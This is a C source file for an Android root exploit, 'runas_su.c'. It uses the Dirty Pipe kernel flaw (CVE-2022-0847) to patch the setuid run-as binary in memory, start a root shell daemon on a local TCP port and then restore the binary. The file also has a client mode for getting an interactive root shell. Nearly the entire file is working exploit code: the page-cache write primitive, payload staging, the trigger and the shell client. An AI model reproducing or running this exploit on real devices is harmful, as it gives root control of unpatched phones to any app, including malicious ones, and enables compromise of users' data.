/* runas_su.c — "su for every app" via Dirty Pipe + run-as hijack.
 *
 * Assumes the target device runs an unpatched kernel 5.8–5.16 (Dirty Pipe,
 * CVE-2022-0847) AND ships with SELinux disabled or permissive (common on
 * budget Chinese devices: ro.build.selinux=0 / permissive userdebug builds).
 *
 * Flow:
 *   1. stage /data/local/tmp/ssrv (root TCP shell daemon, mode 0755)
 *   2. Dirty-Pipe-inject a tiny stub into /system/bin/run-as (offset 1)
 *   3. exec run-as -> stub runs as euid 0 (setuid bit, SELinux off)
 *      -> execve /data/local/tmp/ssrv -> daemon listens on 127.0.0.1:PORT
 *   4. restore run-as via Dirty Pipe
 *   5. any app connects to 127.0.0.1:PORT -> root shell
 *
 * Build: zig cc -target aarch64-linux-musl -static -O2 -o runas-su runas_su.c
 * Usage:
 *   ./runas-su /system/bin/run-as [port]     # stage + start (default port 5557)
 *   ./runas-su --client [port]               # interactive root shell over TCP
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <poll.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#include "stub_bytes.h"
#include "ssrv_bytes.h"

#define DEFAULT_PORT 5557
#define SERVER_PATH "/data/local/tmp/ssrv"
#ifndef PAGE_SIZE
#define PAGE_SIZE 4096
#endif

static int valid_port(int port) {
    return port > 0 && port <= 65535;
}

/* ---- Dirty Pipe primitive (Kellermann) --------------------------------- */
static void prepare_pipe(int p[2]) {
    if (pipe(p)) _exit(100);
    const unsigned pipe_size = fcntl(p[1], F_GETPIPE_SZ);
    static char buffer[4096];
    for (unsigned r = pipe_size; r > 0;) {
        unsigned n = r > sizeof(buffer) ? sizeof(buffer) : r;
        if (write(p[1], buffer, n) < 0) _exit(101);
        r -= n;
    }
    for (unsigned r = pipe_size; r > 0;) {
        unsigned n = r > sizeof(buffer) ? sizeof(buffer) : r;
        if (read(p[0], buffer, n) < 0) _exit(102);
        r -= n;
    }
}

static int dp_write_at(const char *filename, loff_t offset,
                       const unsigned char *data, size_t len) {
    if (offset % PAGE_SIZE == 0) { fprintf(stderr, "page boundary\n"); return -1; }
    if (offset + (loff_t)len > (loff_t)((offset | (PAGE_SIZE - 1)) + 1)) {
        fprintf(stderr, "crosses page boundary\n"); return -1;
    }
    int fd = open(filename, O_RDONLY);
    if (fd < 0) { perror("open"); return -1; }
    struct stat st;
    if (fstat(fd, &st) < 0 || (loff_t)(offset + (loff_t)len) > st.st_size) {
        fprintf(stderr, "file too small\n");
        close(fd);
        return -1;
    }
    int p[2];
    prepare_pipe(p);
    --offset;
    ssize_t n = splice(fd, &offset, p[1], NULL, 1, 0);
    if (n != 1) {
        fprintf(stderr, "splice failed\n");
        close(p[0]);
        close(p[1]);
        close(fd);
        return -1;
    }
    n = write(p[1], data, len);
    close(p[0]);
    close(p[1]);
    close(fd);
    if (n != (ssize_t)len) { fprintf(stderr, "short write\n"); return -1; }
    return 0;
}

/* ---- stage mode -------------------------------------------------------- */
static int stage(const char *suid_path, int port, const char *server_path) {
    char portstr[16];
    snprintf(portstr, sizeof(portstr), "%d", port);

    /* 1. read the original bytes we will clobber (offset 1..1+sizeof(stub_elfcode)) */
    int fd = open(suid_path, O_RDONLY);
    if (fd < 0) { perror("run-as open"); return 1; }
    unsigned char *orig = malloc(sizeof(stub_elfcode));
    if (!orig) { close(fd); return 1; }
    if (lseek(fd, 1, SEEK_SET) < 0 || read(fd, orig, sizeof(stub_elfcode)) != (ssize_t)sizeof(stub_elfcode)) {
        fprintf(stderr, "run-as too small for stub (%u bytes clobbered)\n",
                (unsigned)sizeof(stub_elfcode));
        free(orig);
        close(fd);
        return 1;
    }
    close(fd);

    /* 2. stage the root server */
    fd = open(server_path, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd < 0) { perror("ssrv open"); free(orig); return 1; }
    size_t total = sizeof(ssrv_bytes);
    ssize_t off = 0;
    while (off < (ssize_t)total) {
        ssize_t w = write(fd, ssrv_bytes + off, total - (size_t)off);
        if (w < 0) {
            perror("ssrv write");
            close(fd);
            free(orig);
            return 1;
        }
        if (w == 0) {
            fprintf(stderr, "ssrv write stalled\n");
            close(fd);
            free(orig);
            return 1;
        }
        off += w;
    }
    close(fd);
    chmod(server_path, 0755);

    /* 3. inject the stub into run-as */
    printf("[+] injecting stub into %s\n", suid_path);
    if (dp_write_at(suid_path, 1, stub_elfcode, sizeof(stub_elfcode)) != 0) {
        free(orig);
        return 1;
    }

    /* 4. exec run-as; the stub hands argv[1] (port) to the server */
    printf("[+] triggering run-as (port %d) ...\n", port);
    pid_t pid = fork();
    if (pid < 0) {
        fprintf(stderr, "fork failed\n");
        printf("[+] restoring %s\n", suid_path);
        if (dp_write_at(suid_path, 1, orig, sizeof(stub_elfcode)) != 0) {
            fprintf(stderr, "restore failed!\n");
        }
        free(orig);
        return 1;
    }
    if (pid == 0) {
        char *av[] = {(char *)suid_path, portstr, (char *)server_path, NULL};
        char *ep[] = {NULL};
        execve(suid_path, av, ep);
        _exit(127);
    }
    int st = 0;
    waitpid(pid, &st, 0);

    /* 5. restore run-as */
    printf("[+] restoring %s\n", suid_path);
    if (dp_write_at(suid_path, 1, orig, sizeof(stub_elfcode)) != 0) {
        fprintf(stderr, "restore failed!\n");
    }
    free(orig);

    printf("[+] done. root shell daemon on 127.0.0.1:%d\n", port);
    printf("[+] any app can connect (SELinux off): e.g. ./runas-su --client %d\n", port);
    return 0;
}

/* ---- client mode ------------------------------------------------------- */
static int client(int port) {
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) { perror("socket"); return 1; }
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    sa.sin_port = htons((unsigned short)port);
    if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        perror("connect (is the daemon up?)"); return 1;
    }
    printf("[+] connected to 127.0.0.1:%d — root shell. exit = Ctrl-D.\n", port);
    char buf[4096];
    int stdin_open = 1;
    for (;;) {
        struct pollfd fds[2] = {
            {.fd = fd, .events = POLLIN},
            {.fd = stdin_open ? 0 : -1, .events = POLLIN},
        };
        int r = poll(fds, 2, -1);
        if (r < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (fds[0].revents & (POLLIN | POLLHUP | POLLERR)) {
            ssize_t n = read(fd, buf, sizeof(buf));
            if (n <= 0) break;
            write(1, buf, (size_t)n);
        }
        if (stdin_open && (fds[1].revents & (POLLIN | POLLHUP | POLLERR))) {
            ssize_t n = read(0, buf, sizeof(buf));
            if (n <= 0) {
                /* stdin EOF: half-close the socket so the remote shell
                 * exits, then keep draining its output until EOF. */
                stdin_open = 0;
                shutdown(fd, SHUT_WR);
            } else {
                write(fd, buf, (size_t)n);
            }
        }
    }
    close(fd);
    return 0;
}

int main(int argc, char **argv) {
    if (argc >= 2 && strcmp(argv[1], "--client") == 0) {
        int port = argc > 2 ? atoi(argv[2]) : DEFAULT_PORT;
        if (!valid_port(port)) {
            fprintf(stderr, "invalid port %d (use 1-65535)\n", port);
            return 1;
        }
        return client(port);
    }
    if (argc < 2) {
        fprintf(stderr, "Usage:\n"
                        "  %s /system/bin/run-as [port]   stage + start su daemon\n"
                        "  %s --client [port]             interactive root shell\n",
                argv[0], argv[0]);
        return 1;
    }
    int port = argc > 2 ? atoi(argv[2]) : DEFAULT_PORT;
    if (!valid_port(port)) port = DEFAULT_PORT;
    const char *srv = argc > 3 ? argv[3] : SERVER_PATH;
    return stage(argv[1], port, srv);
}